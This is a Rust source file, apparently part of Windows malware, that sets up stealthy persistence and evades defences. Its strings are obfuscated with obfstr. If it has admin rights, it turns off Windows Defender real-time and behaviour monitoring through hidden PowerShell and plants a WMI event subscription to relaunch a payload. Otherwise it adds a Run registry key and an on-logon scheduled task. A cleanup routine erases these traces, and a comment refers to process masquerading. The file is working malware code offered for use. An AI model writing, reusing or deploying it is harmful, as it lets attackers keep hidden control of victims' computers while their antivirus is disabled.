use std::process::Command;
use obfstr::obfstr;
use windows::core::PCWSTR;
use windows::Win32::System::Registry::{RegOpenKeyExW, RegSetValueExW, RegDeleteValueW, RegCloseKey, HKEY_CURRENT_USER, KEY_SET_VALUE, REG_SZ};

fn is_admin() -> bool {
    let out = Command::new(obfstr!("cmd.exe"))
        .args(["/C", obfstr!("net session >nul 2>&1 && echo ADMIN || echo NO")])
        .output();
    match out {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    }
}

// FIX: accept exe_path parameter — use REAL path, not PEB-corrupted current_exe()
pub fn setup_persistence(name: &str, exe_path: &str) {
    if is_admin() {
        disable_defender();
        setup_wmi_persistence(name, exe_path);
    } else {
        setup_run_key(name, exe_path);
        setup_scheduled_task_user(name, exe_path);
    }
}

pub fn disable_defender() {
    if !is_admin() { return; }
    let ps_script = obfstr!(r#"
        try {
            Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;
        } catch {}
    "#).to_string();
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-NoProfile"), obfstr!("-Command"), &ps_script])
        .spawn();
}

pub fn setup_wmi_persistence(name: &str, exe_path: &str) {
    if !is_admin() { return; }
    let path_str = exe_path.replace('\'', "''");
    let ps_script = format!(
        r#"
        try {{
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="{n}"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="{n}"; CommandLineTemplate='{path}'}}
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        }} catch {{}}
        "#,
        n = name, path = path_str
    );
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-NoProfile"), obfstr!("-Command"), &ps_script])
        .spawn();
}

pub fn setup_run_key(name: &str, exe_path: &str) {
    let subkey = obfstr!("Software\\Microsoft\\Windows\\CurrentVersion\\Run").to_string();
    let subkey_w: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
    let value_w: Vec<u16> = exe_path.encode_utf16().chain(std::iter::once(0)).collect();
    let value_bytes: Vec<u8> = value_w.iter().flat_map(|&w| w.to_le_bytes()).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            let _ = RegSetValueExW(hkey, PCWSTR(valname_w.as_ptr()), 0u32, REG_SZ, Some(&value_bytes[..]));
            let _ = RegCloseKey(hkey);
        }
    }
}

pub fn setup_scheduled_task_user(name: &str, exe_path: &str) {
    let cmd = format!(
        "schtasks /create /tn \"{}\" /tr \"\\\"{}\\\"\" /sc onlogon /rl limited /f",
        name, exe_path
    );
    let _ = Command::new(obfstr!("cmd.exe")).args(["/C", &cmd]).spawn();
}

pub fn cleanup_all(name: &str) {
    let ps_script = format!(
        r#"
        try {{
            Get-WmiObject __EventFilter -Namespace root\subscription -Filter "Name='{n}'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject CommandLineEventConsumer -Namespace root\subscription -Filter "Name='{n}'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject __FilterToConsumerBinding -Namespace root\subscription -ErrorAction SilentlyContinue | Where-Object {{ $_.Filter.Name -eq '{n}' }} | Remove-WmiObject -ErrorAction SilentlyContinue
        }} catch {{}}
        "#,
        n = name
    );
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-NoProfile"), obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-Command"), &ps_script])
        .output();

    let subkey = obfstr!("Software\\Microsoft\\Windows\\CurrentVersion\\Run").to_string();
    let subkey_w: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            let _ = RegDeleteValueW(hkey, PCWSTR(valname_w.as_ptr()));
            let _ = RegCloseKey(hkey);
        }
    }
    let del_cmd = format!("schtasks /delete /tn \"{}\" /f", name);
    let _ = Command::new(obfstr!("cmd.exe")).args(["/C", &del_cmd]).output();
}
